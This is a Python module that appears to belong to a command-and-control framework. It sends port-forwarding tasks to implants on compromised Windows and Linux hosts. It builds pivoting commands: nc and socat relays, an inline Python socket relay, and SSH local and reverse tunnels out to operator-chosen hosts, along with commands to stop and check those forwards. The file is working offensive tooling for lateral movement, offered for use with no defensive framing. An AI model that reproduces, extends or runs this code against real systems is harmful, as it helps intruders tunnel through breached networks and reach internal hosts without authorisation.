"""
Port Forward — Port forwarding through implant
"""

import time
import socket
import threading
import logging
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, pivot_manager


class PortForward:
    """
    Port forwarding module
    
    Methods:
    - Local port forwarding
    - Remote port forwarding
    - Dynamic port forwarding
    - TCP port forwarding
    - UDP port forwarding
    - Multi-port forwarding
    """
    
    @staticmethod
    def create(implant_id: str, local_port: int, remote_host: str, remote_port: int,
               protocol: str = "tcp") -> Optional[int]:
        """
        Create port forward through implant
        
        Args:
            implant_id: Beacon ID
            local_port: Local port to listen on
            remote_host: Remote host to forward to
            remote_port: Remote port to forward to
            protocol: Protocol (tcp, udp)
            
        Returns:
            Task ID or None
        """
        cmd = f"portfwd.exe --local {local_port} --remote {remote_host}:{remote_port} --protocol {protocol}"
        
        task_id = manager.add_task(implant_id, cmd)
        if task_id:
            pivot_manager.create_portfwd(implant_id, local_port, remote_host, remote_port)
        
        return task_id
    
    @staticmethod
    def create_linux(implant_id: str, local_port: int, remote_host: str, remote_port: int,
                     protocol: str = "tcp") -> Optional[int]:
        """
        Create port forward on Linux implant
        
        Args:
            implant_id: Beacon ID
            local_port: Local port
            remote_host: Remote host
            remote_port: Remote port
            protocol: Protocol
            
        Returns:
            Task ID or None
        """
        if protocol == "tcp":
            cmd = f"nc -l -p {local_port} -c 'nc {remote_host} {remote_port}' 2>/dev/null &"
        else:
            cmd = f"socat UDP-LISTEN:{local_port},fork UDP:{remote_host}:{remote_port} &"
        
        task_id = manager.add_task(implant_id, cmd)
        if task_id:
            pivot_manager.create_portfwd(implant_id, local_port, remote_host, remote_port)
        
        return task_id
    
    @staticmethod
    def create_python(implant_id: str, local_port: int, remote_host: str, remote_port: int) -> Optional[int]:
        """
        Create port forward using Python on implant
        
        Args:
            implant_id: Beacon ID
            local_port: Local port
            remote_host: Remote host
            remote_port: Remote port
            
        Returns:
            Task ID or None
        """
        script = f"""
import socket
import threading
import sys

LOCAL_PORT = {local_port}
REMOTE_HOST = "{remote_host}"
REMOTE_PORT = {remote_port}

def handle_client(client_sock):
    try:
        remote_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        remote_sock.connect((REMOTE_HOST, REMOTE_PORT))
        
        def forward(src, dst):
            while True:
                try:
                    data = src.recv(4096)
                    if not data:
                        break
                    dst.send(data)
                except:
                    break
            src.close()
            dst.close()
        
        threading.Thread(target=forward, args=(client_sock, remote_sock)).start()
        threading.Thread(target=forward, args=(remote_sock, client_sock)).start()
        
    except Exception:
        client_sock.close()

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', LOCAL_PORT))
sock.listen(5)

while True:
    client, _ = sock.accept()
    threading.Thread(target=handle_client, args=(client,)).start()
"""
        task_id = manager.add_task(implant_id, f'python3 -c "{script}"')
        if task_id:
            pivot_manager.create_portfwd(implant_id, local_port, remote_host, remote_port)
        
        return task_id
    
    @staticmethod
    def create_ssh(implant_id: str, local_port: int, remote_host: str, remote_port: int,
                   ssh_host: str, ssh_user: str, ssh_port: int = 22) -> Optional[int]:
        """
        Create SSH port forward
        
        Args:
            implant_id: Beacon ID
            local_port: Local port
            remote_host: Remote host
            remote_port: Remote port
            ssh_host: SSH host
            ssh_user: SSH user
            ssh_port: SSH port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'ssh -L {local_port}:{remote_host}:{remote_port} {ssh_user}@{ssh_host} -p {ssh_port} -N -f'
        )
    
    @staticmethod
    def create_ssh_remote(implant_id: str, remote_port: int, local_host: str, local_port: int,
                          ssh_host: str, ssh_user: str, ssh_port: int = 22) -> Optional[int]:
        """
        Create SSH remote port forward (reverse tunnel)
        
        Args:
            implant_id: Beacon ID
            remote_port: Remote port on SSH server
            local_host: Local host to forward from
            local_port: Local port to forward from
            ssh_host: SSH host
            ssh_user: SSH user
            ssh_port: SSH port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'ssh -R {remote_port}:{local_host}:{local_port} {ssh_user}@{ssh_host} -p {ssh_port} -N -f'
        )
    
    @staticmethod
    def stop(implant_id: str, local_port: int) -> Optional[int]:
        """
        Stop port forward
        
        Args:
            implant_id: Beacon ID
            local_port: Local port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'taskkill /F /IM portfwd.exe 2>nul || pkill -f "portfwd.*{local_port}"'
        )
    
    @staticmethod
    def stop_all(implant_id: str) -> Optional[int]:
        """
        Stop all port forwards
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'taskkill /F /IM portfwd.exe 2>nul || pkill -f portfwd'
        )
    
    @staticmethod
    def check(implant_id: str, local_port: int) -> Optional[int]:
        """
        Check if port forward is running
        
        Args:
            implant_id: Beacon ID
            local_port: Local port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'netstat -an | findstr ":{local_port}" || ss -tlnp | grep ":{local_port}"'
        )
    
    @staticmethod
    def create_multi(implant_id: str, forwards: List[Dict[str, Any]]) -> List[Optional[int]]:
        """
        Create multiple port forwards
        
        Args:
            implant_id: Beacon ID
            forwards: List of forward configurations
            
        Returns:
            List of task IDs
        """
        results = []
        for fwd in forwards:
            local_port = fwd.get("local_port")
            remote_host = fwd.get("remote_host")
            remote_port = fwd.get("remote_port")
            protocol = fwd.get("protocol", "tcp")
            
            if local_port and remote_host and remote_port:
                task = PortForward.create(implant_id, local_port, remote_host, remote_port, protocol)
                results.append(task)
                time.sleep(0.5)
        
        return results
